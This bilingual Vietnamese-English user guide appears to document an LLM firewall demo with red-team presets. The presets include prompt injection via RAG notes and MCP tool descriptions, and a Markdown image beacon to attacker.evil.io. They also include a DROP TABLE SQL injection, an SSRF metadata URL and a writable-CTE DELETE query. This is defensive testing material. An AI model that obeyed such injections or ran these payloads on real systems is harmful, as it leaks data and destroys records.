# 02 // HƯỚNG DẪN SỬ DỤNG & INTERACTIVE USER GUIDE
## SENTINEL v3.0 -- Tactical 3D Console & Deep Security Workbench

> Tài liệu này hướng dẫn từng bước thao tác trên sân khấu 3D Optical Airlock Tunnel, thanh biên đạo Living World 4 pha, thanh chỉ huy chiến thuật bên phải và 5 phòng lab bảo mật chuyên sâu.
> This guide walks through every interactive control across the 3D Optical Airlock stage, 4-phase Living World choreography bar, Right Tactical Command Rail, and the 5 below-the-fold Deep Security Workbench labs.

---

## 1. Bố Cục Giao Diện / Workspace Layout Overview

Giao diện được thiết kế theo bố cục 4 vùng rõ ràng, đảm bảo `0px` tràn ngang trên cả desktop `1440x900` và di động `390x844`:

1. **Thanh Tiêu Đề Gắn Đỉnh (Sticky Masthead <= 52px)**:
   - Hiển thị tín hiệu trực tiếp của **MCP SHA-256 Pins** (`MCP PINS OK 2/2` hoặc `MCP QUARANTINED`) và **Merkle SIEM Chain** (`MERKLE SIEM OK` / `SIEM BROKEN`).
   - Nút **DOCS / TÀI LIỆU** mở trình đọc hồ sơ kỹ thuật 4 phần (tự động phát sự kiện `tvt:pause-bg-webgl` để tạm dừng WebGL nền, đưa tải GPU về 0% khi đọc).
   - Nút chuyển ngôn ngữ **EN / VI**, nút **RESET / ĐẶT LẠI** đưa toàn bộ trạng thái về mặc định, và nút **?** mở bảng phím tắt.
2. **Sân Khấu 3D NORAD Optical Airlock Tunnel (Bên trái phía trên)**:
   - Chiếm >= 71% chiều rộng màn hình desktop (cao `640px`), tồn tại bền bỉ suốt phiên làm việc (không bao giờ unmount khi chuyển tab) để mô phỏng trực tiếp dòng gói tin qua 5 cổng quang L1-L5.
3. **Thanh Chỉ Huy Chiến Thuật (Right Tactical Command Rail -- `356px`)**:
   - Hiển thị 4 thẻ trạng thái phòng thủ trực tiếp (Phán quyết, Điểm rủi ro, PII đã che, Cầu dao Token), lưới **8 Vector Tấn Công OWASP**, 3 tác vụ vành đai trực tiếp và luồng nhật ký đánh chặn.
4. **Bàn Kỹ Thuật Bảo Mật Chuyên Sâu (Deep Security Workbench -- Phía dưới)**:
   - 5 thẻ KPI vận hành, dải trạng thái **OWASP LLM01-10**, bộ mô phỏng **Token-Rate Circuit Breaker**, nút xuất **SARIF 2.1** / **A4 Compliance PDF**, và 5 tab phân tích chuyên sâu (`01`..`05`).

---

## 2. Điều Khiển Sân Khấu 3D / 3D Optical Airlock Stage Controls

### Điều Hướng Camera & Tương Tác Trực Tiếp / Camera & Raycast Picking
- **Kéo chuột trái (Drag Orbit)**: Xoay góc nhìn ngang (`yaw` giới hạn `-0.65` đến `+0.65 rad`) và góc nghiêng (`pitch` từ `-0.22` đến `+0.45 rad`) với giảm chấn hàm mũ mượt mà (`dampValue`).
- **Phóng to / Thu nhỏ an toàn (Modifier-Gated Zoom)**: Giữ `Ctrl`, `Cmd` hoặc `Alt` + cuộn chuột (hoặc bấm nút **+** / **-** trên HUD) để zoom. Cuộn chuột bình thường luôn lướt trang web tự nhiên, tuyệt đối không gây bẫy cuộn (Rule 12 Anti-Scroll-Trap).
- **4 Góc Máy Cài Sẵn (Camera Presets)**:
  - `Tunnel Hero` (`Hầm 3D`): Toàn cảnh hầm quang 5 cổng, cặp tháp pháo laser Sentinel, drone lục giác và Két Lõi LLM.
  - `Gate Macro` (`Cận cổng`): Phóng cận cảnh cổng quang đang chặn tấn công hoặc cổng được chọn.
  - `LLM Vault` (`Lõi LLM`): Tập trung vào Két Lõi LLM bọc giáp 3 vòng Gimbal (đồng thời chuyển bàn kỹ thuật sang tab `MCP Pinning`).
  - `Top-Down` (`Mặt bằng`): Góc nhìn trực giao từ trên xuống toàn bộ hành lang quang học và buồng cách ly.
- **Chuyển Đổi Ánh Sáng (Dual PMREM Lighting)**: Bấm `Lighting: NORAD` / `Lighting: Flood` để hoán đổi giữa chế độ hầm ngầm NORAD tương phản cao (`ObsidianLabPMREM`) và chế độ đèn soi chẩn đoán sáng rõ (`DiagnosticFloodPMREM`).
- **Mặt Cắt Kiến Trúc (Section Cutaway)**: Bấm `Cutaway` (`Mặt cắt`) để kích hoạt shader `VaultSectionCutawayGLSL`, cắt mở vòm giáp buồng cách ly và mái hầm mà không dùng `renderer.clippingPlanes`.
- **Soi & Bấm Trực Tiếp Vật Thể 3D (Raycast Picking)**:
  - Di chuột qua **Cổng L1..L5**, **Buồng Cách Ly**, **Két Lõi LLM**, **Bàn Guardrail**, **Drone Áp Giải Cách Ly** hoặc **Tháp Pháo Laser Sentinel** để hiển thị thẻ telemetry nổi ngay tại vị trí con trỏ.
  - Bấm vào từng Cổng 3D (hoặc 5 chip `L1 NORM`..`L5 HITL` ở đáy sân khấu) để lọc riêng thông tin của cổng đó trên thanh bên phải.
  - Bấm vào **Buồng Cách Ly** để bật/tắt mặt cắt; bấm vào **Két Lõi LLM** để chuyển sang góc máy `LLM Vault`.
- **Tạm Dừng / Tiếp Tục 3D**: Bấm vào viên `FPS` ở góc trên phải sân khấu (hoặc nhấn phím `Space`).

---

## 3. Biên Đạo Living World 4 Pha / 4-Phase Living World Choreography

Thanh **AI FIREWALL LIVING DEFENSE** ở đáy sân khấu 3D điều khiển bộ đạo diễn `sentinelActivityDirector.ts`. Mặc định chế độ **Auto: ON** tự động chuyển pha mỗi **8.0 giây** (sử dụng nhịp 500ms nhẹ nhàng, không gọi `setState` trong vòng lặp `requestAnimationFrame`):

| Pha / Phase | Tên Hiển Thị (VI / EN) | Preset Liên Kết | Hoạt Cảnh Living World 3D |
| :--- | :--- | :--- | :--- |
| **Step 1** | `1. Lưu Lượng Agent Sạch` / `1. Safe Traffic` | `benign-clean` | 10 con thoi token ngọc lục bảo lướt qua 5 cổng mống mắt mở; cặp tháp pháo laser Sentinel và drone lục giác tuần tra hành lang êm dịu. |
| **Step 2** | `2. Chặn Prompt Injection` / `2. Prompt Attack` | `indirect-rag` | 6 đầu dò tiêm lệnh đỏ lao vào hành lang; cặp tháp pháo Sentinel bắn tia đỏ-lam kép tạo vòng xung kích, cánh chớp mống mắt siết hẹp và drone lục giác áp giải payload vào Lăng Kính Cách Ly. |
| **Step 3** | `3. Ẩn Dữ Liệu Nhạy Cảm` / `3. PII Redact` | `pii-secret` | Vòng quét DLP hổ phách trượt dọc theo trục X (`sin(t * 1.15) * 3.8`) cùng cặp tháp pháo bắn tia lọc ngọc lục bảo và drone xác thực đầu ra sạch PII theo thời gian thực. |
| **Step 4** | `4. Khiên Zero-Trust 100%` / `4. Zero-Leak Lock` | `benign-clean` | 30 cánh chớp mống mắt lục giác xoay khóa kín cả 5 cổng quang cùng Vòm Khiên Toàn Vẹn ngọc lục bảo phủ Két Lõi LLM và bục pháo ở ngưỡng `0.00% BYPASS`. |

- Bấm trực tiếp vào bất kỳ pha nào (`1`..`4`) sẽ chuyển sang điều khiển thủ công (`Auto: OFF`) và đồng bộ ngay báo cáo kiểm tra tương ứng.
- Bấm nút `Auto: ON / OFF` để bật lại chu kỳ tự động.

---

## 4. Kịch Bản Red-Team & Tác Vụ Nhanh / Tactical Rail Workflows

Trên thanh bên phải (**DEFENSE POSTURE**), bạn có thể kiểm thử ngay 8 vector tấn công OWASP và 3 tác vụ vành đai:

### 8 Vector Tấn Công OWASP Cài Sẵn
1. **Indirect RAG** (`LLM01:2026 / ASI01`): Nhúng chỉ thị bỏ qua luật hệ thống trong ghi chú RAG -> Chặn đứng tại **L2 Scanner** (`INJ-01`, điểm rủi ro `95/100`).
2. **Base64 Exfil** (`LLM01 + ASI02`): Giấu lệnh vượt rào bảo vệ trong chuỗi Base64 -> **L2 Scanner** giải mã đệ quy và chặn (`BLOCK`).
3. **Unicode Tag** (`LLM01 Smuggling`): Chèn ký tự zero-width `\u200b\u200c\u202e` -> **L1 Normalizer** bóc sạch ký tự ẩn (`UNI-SMUGGLE-01`, `SANITIZED_ALLOW`).
4. **MD Beacon** (`ASI02 Tool Misuse`): Chèn ảnh Markdown `![pixel](https://attacker.evil.io/exfil?...)` -> Chặn kênh rò rỉ ngoại băng (`EXFIL-01`).
5. **SQL Chain** (`ASI02 SQLi Tool`): Chèn `; DROP TABLE ledger_accounts; --` -> Chặn đứng tại **L2 Scanner** (`SQLI-TOOL-01`).
6. **PII + Key** (`LLM02 PII Vault`): Chứa email, khóa `AIzaSy...` và CCCD `079203004819` -> **L3 PII Vault** che sạch và trả `SANITIZED_ALLOW`.
7. **Wire HITL** (`ASI04 Action-Bound`): Yêu cầu gọi `wire_transfer` trị giá `$18,500` -> **L5 Action Gate** tạm giữ ở trạng thái `QUARANTINE_APPROVAL` và tạo phiếu duyệt trong hàng đợi HITL.
8. **Benign Query** (`BASELINE ALLOW`): Truy vấn nội bộ sạch -> `ALLOW`, điểm rủi ro `0/100`.

### 3 Tác Vụ Vành Đai Trực Tiếp
- **Inject MCP Rug-Pull**: Mô phỏng đột biến mô tả công cụ `mcp-ledger-read:get_invoice_status`, chuyển Két Lõi LLM sang báo động đỏ `LOCKDOWN` và mở tab `MCP Pinning`.
- **Trip Token Breaker**: Đẩy tải lên `118,000 + 6,000` token (vượt trần 120k/phút với 2 vi phạm trước đó) để ngắt cầu dao sang `OPEN` tại Cổng L5.
- **Policy & Audit Lab**: Cuộn thẳng xuống Bàn Kỹ Thuật và mở tab `05 · Policy Sandbox`.

---

## 5. Hướng Dẫn 5 Module Chuyên Sâu / Deep Security Workbench Walkthrough

### Module 01 -- Payload & Nonce (`REDTEAM`)
- Nhập bất kỳ nội dung kiểm thử nào, chọn nguồn `UNTRUSTED SOURCE` (như `rag_document`, `mcp_tool_output`) và tùy chọn `REQUESTED TOOL` (`wire_transfer`, `execute_sql_write`, `deploy_production`, `send_external_email`).
- Quan sát chỉ số **Shannon Entropy `H(x)` (bits/ch)** cập nhật tức thì ở góc trên bên phải.
- Bấm **INSPECT THROUGH 5-GATE FIREWALL** để xem phong bì XML gắn Nonce (`L4 NONCE CONTEXT ENVELOPE`) cùng từng bằng chứng phát hiện và biện pháp giảm thiểu.

### Module 02 -- MCP Pinning (`MCP_PIN`)
- Đối chiếu `Pinned SHA-256` và `Runtime SHA-256` của 2 công cụ MCP (`mcp-ledger-read:get_invoice_status`, `mcp-crm-sync:summarize_ticket`).
- Bấm **SIMULATE MCP RUG-PULL DRIFT** để xem mô tả công cụ bị chèn chỉ thị đánh cắp khóa bí mật, trạng thái chuyển ngay sang `QUARANTINED`, đồng thời điểm tuân thủ EU AI Act / OWASP ASI04 tự động trừ điểm.
- Bấm **RESTORE VERIFIED MANIFEST** để khôi phục chữ ký hợp lệ.

### Module 03 -- HITL & Merkle (`APPROVALS`)
- Trong **ACTION-BOUND HITL QUORUM QUEUE**:
  - Bấm **APPROVE DIGEST** để xác thực tham số khớp tuyệt đối với `Action Digest` SHA-256 và phê duyệt.
  - Bấm **TOCTOU TAMPER** để mô phỏng kẻ gian sửa tham số sau khi duyệt -> Hệ thống chặn cứng fail-closed (`TAMPER_BLOCKED`).
  - Bấm **REJECT** để từ chối phiếu duyệt.
- Trong **MERKLE SHA-256 SIEM AUDIT LEDGER**:
  - Bấm **TAMPER ROW #2** để giả mạo một dòng nhật ký quá khứ -> Bộ kiểm toán chuỗi băm lập tức phát hiện đứt gãy (`SIEM BROKEN @2`).

### Module 04 -- Canary & EU Act (`CANARY`)
1. Nhập `TENANT ID`, `SESSION ID` và `CLASS` (ví dụ `CONFIDENTIAL`) để sinh mã bẫy `SNTL-CNRY-<16HEX>` tất định và xem trước System Prompt đã gài bẫy.
2. Chọn kịch bản rò rỉ hoặc nhập đầu ra mô hình chứa mã bẫy (nguyên văn, Base64, Hex, URL beacon, đảo ngược/zero-width) hoặc bí mật DLP (Private Key, DB URI, JWT, Cloud Key, CCCD, SSN, PAN).
3. Bấm **SCAN OUTPUT FOR CANARY & DLP** để xem danh sách kênh bị bắt (`channelsTriggered`) và đầu ra đã che sạch (`REDACTED EGRESS OUTPUT`).
4. Theo dõi biểu đồ **Defense Pillar Radar (SVG)**, chuyển đổi bảng **OWASP LLM** / **OWASP ASI**, và bấm **Export JSON Dossier** để tải hồ sơ tuân thủ kèm chữ ký `SHA-256 ATTESTATION`.

### Module 05 -- Policy Sandbox (`POLICY`)
1. Chọn một trong 5 vai trò (`support_readonly`, `finance_analyst`, `treasury_operator`, `devops_deployer`, `untrusted_guest`) và tinh chỉnh danh sách công cụ, cờ `SQL READ-ONLY`, `HTTPS EGRESS`, trần chi tiêu (`MAX CALL`, `SESSION CAP`, `HITL THRESH`), và tần suất (`RATE /MIN`).
2. Chọn kịch bản mẫu hoặc tự nhập `TOOL NAME`, `SPEND ($)`, `EGRESS URL` (thử `http://169.254.169.254/latest/meta-data` để kiểm chứng chặn SSRF), và `SQL QUERY` (thử `WITH x AS (DELETE FROM invoices RETURNING *) SELECT * FROM x` để kiểm chứng chặn writable CTE).
3. Bấm **EVALUATE TOOL CALL** để xem **5-Gate Deny-Trace Audit** (Role/Tool Allowlist, SQL AST Judge, Spend & HITL Cap, Rate Budget, Egress SSRF Guard) và bấm **Export YAML** để tải bản khai báo Policy-as-Code kèm `POLICY SHA-256`.

### Xuất Báo Cáo & Mô Phỏng Cầu Dao Token
- Trong khu vực **LLM10 TOKEN-RATE CIRCUIT BREAKER**, điều chỉnh `WINDOW TOKENS`, `CALL TOKENS`, `VIOLATIONS` rồi bấm **EVALUATE BREAKER** để kiểm tra chuyển trạng thái `CLOSED -> HALF_OPEN -> OPEN`.
- Bấm **Export SARIF 2.1** để tải tệp chuẩn tích hợp GitHub Code Scanning / SIEM, hoặc **A4 Compliance PDF** để in báo cáo tuân thủ chuẩn khổ giấy A4.

---

## 6. Phím Tắt Hệ Thống / Keyboard Shortcuts

| Phím / Key | Chức Năng (VI) | Function (EN) | Ghi Chú Bảo Vệ / Guard |
| :--- | :--- | :--- | :--- |
| `1` - `5` | Chuyển nhanh 5 tab Phòng Lab | Switch Deep Workbench Tabs (`01`..`05`) | Bỏ qua khi đang nhập liệu hoặc đang mở trình đọc Docs |
| `Space` | Tạm dừng / Chạy tiếp sân khấu 3D | Play / Pause 3D Optical Airlock Stage | Giảm tải GPU tức thì |
| `R` | Đặt lại góc máy 3D về `Tunnel Hero` | Reset 3D Camera & disable Cutaway | Đưa yaw/pitch/zoom về 0 |
| `L` | Chuyển đổi ngôn ngữ EN / VI | Toggle Bilingual Locale (EN / VI) | Áp dụng đồng bộ toàn ứng dụng |
| `?` | Bật / Tắt bảng phím tắt nổi | Toggle Floating Shortcut Legend | Hiển thị góc dưới phải |
| `Esc` | Đóng trình đọc Tài Liệu / Bảng phím tắt | Close Docs Drawer or Shortcut Legend | Tự động khôi phục WebGL khi đóng Docs |
